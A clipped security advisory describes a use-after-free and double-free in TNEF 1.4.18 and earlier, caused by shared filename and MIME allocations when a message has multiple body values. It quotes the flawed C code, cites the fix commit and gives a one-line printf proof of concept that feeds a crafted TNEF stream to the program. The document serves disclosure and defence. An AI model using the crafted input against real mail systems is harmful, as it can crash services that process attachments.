---
title: TNEF <= 1.4.18 USE-AFTER-FREE IN GET_BODY_FILES() THROUGH MULTI-VALUE BODY EXTRACTION
source: https://www.rcesecurity.com/advisories/cve-2026-103679/
source_host: www.rcesecurity.com
clip_date: 2026-12-28T23:57:13+08:00
trace_id: 98e49717-65be-4703-ac5e-a4b46df35ce2
content_hash: 79cee5080964e53957909cde016e117d4b0ef172f75752b78528a6f3e218038c
status: synced
tags: []
series: null
feed_source: RCE Security·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 44475244-d011-81c7-bc89-ede4f9528cc3
ioc:
  cves:
    - CVE-2026-103679
  cwes:
    - CWE-416
  hashes:
    - b501bda7e9685b03df0fd6180d12962bceacfbd4
  domains: []
  tools: []
  techniques: []
---

## ADVISORY INFORMATION

-   **Product**: TNEF
-   **Vendor URL**: [https://github.com/verdammelt/tnef](https://github.com/verdammelt/tnef)
-   **CWE**: Use After Free \[CWE-416\]
-   **Date found**: 2026-09-23
-   **Date published**: 2026-12-28
-   **CVSSv4 Score**: 6.9 (CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:L/SC:N/SI:N/SA:N)
-   **CVE**: CVE-2026-103679

## CREDITS

This vulnerability was discovered and researched by Julien Ahrens from RCE Security GmbH.

## VERSIONS AFFECTED

TNEF version 1.4.18 and below

## INTRODUCTION

TNEF is a program for unpacking MIME attachments of type “application/ms-tnef”. This is a Microsoft only attachment. TNEF stands “Transport Neutral Encapsulation Format”. Due to the proliferation of Microsoft Outlook and Exchange mail servers, more and more mail is encapsulated into this format. The TNEF program allows one to unpack the attachments which were encapsulated into the TNEF attachment. Thus alleviating the need to use Microsoft Outlook to view the attachment.

(from the vendor’s homepage)

## VULNERABILITY DETAILS

The save-body path mishandles multiple MAPI RTF or HTML body values. It assigns shared filename and MIME-type allocations to every generated output `File`, then releases those fields independently for each file. A crafted TNEF stream with two body values therefore causes use-after-free and double-free behavior during extraction.

In `src/tnef.c:get_body_files:120-146`, one filename allocation and one MIME-type allocation are shared by all generated files:

```c
if (data)
    {
        int count = 0;
        char *tmp
            = CHECKED_XCALLOC(char,
                              strlen(filename) + strlen(ext) + 1);
        strcpy (tmp, filename);
        strcat (tmp, ext);

        char *mime = CHECKED_XCALLOC(char, strlen(type) + 1);
        strcpy (mime, type);

        /* first get a count */
        while (data[count++]);

        files = (File**)XCALLOC(File*, count + 1);
        for (i = 0; data[i]; i++)
        {
            files[i] = (File*)XCALLOC(File, 1);
            files[i]->name = tmp;
            files[i]->mime_type = mime;
            files[i]->len = data[i]->len;
            files[i]->data
                = CHECKED_XMALLOC(unsigned char, data[i]->len);
            memmove (files[i]->data, data[i]->data, data[i]->len);
        }
    }
```

Later, `parse_file:371-376` writes and frees each output object:

```c
for (; files[j]; j++)
{
    file_write(files[j], directory);
    file_free(files[j]);
    XFREE(files[j]);
}
```

Because `file_free` frees `name` and `mime_type` on every iteration, the second `File` contains dangling pointers after the first iteration. Processing the second file accesses freed memory and can subsequently free the same allocations again.

## PROOF OF CONCEPT

Supply the crafted TNEF stream to an ASAN build of TNEF:

```bash
printf '\x78\x9f\x3e\x22\x00\x00\x01\x03\x90\x06\x00\x3c\x00\x00\x00\x01\x00\x00\x00\x02\x01\x09\x10\x02\x00\x00\x00\x14\x00\x00\x00\x10\x00\x00\x00\x01\x00\x00\x00\x4d\x45\x4c\x41\x00\x00\x00\x00\x41\x41\x41\x41\x14\x00\x00\x00\x10\x00\x00\x00\x01\x00\x00\x00\x4d\x45\x4c\x41\x00\x00\x00\x00\x42\x42\x42\x42\x00\x00' | tnef -K --overwrite --save-body=leak
```

AddressSanitizer reports `heap-use-after-free`, with the stack reaching `munge_fname`, `file_write`, and `parse_file`.

## SOLUTION

The vulnerability was fixed upstream in [https://github.com/verdammelt/tnef/commit/b501bda7e9685b03df0fd6180d12962bceacfbd4](https://github.com/verdammelt/tnef/commit/b501bda7e9685b03df0fd6180d12962bceacfbd4)

## REPORT TIMELINE

-   2026-09-23: Discovery of the vulnerability
-   2026-09-24: Sent vulnerability details to project maintainer
-   2026-09-26: Maintainer response stating they’ll work on a fix
-   2026-10-01: CVE requested from RedHat (responsible CNA)
-   2026-10-01: RedHat assigns CVE-2026-103679
-   2026-11-04: Maintainer fixes this vulnerability in commit b501bda7e9685b03df0fd6180d12962bceacfbd4
-   2026-12-28: Public Disclosure
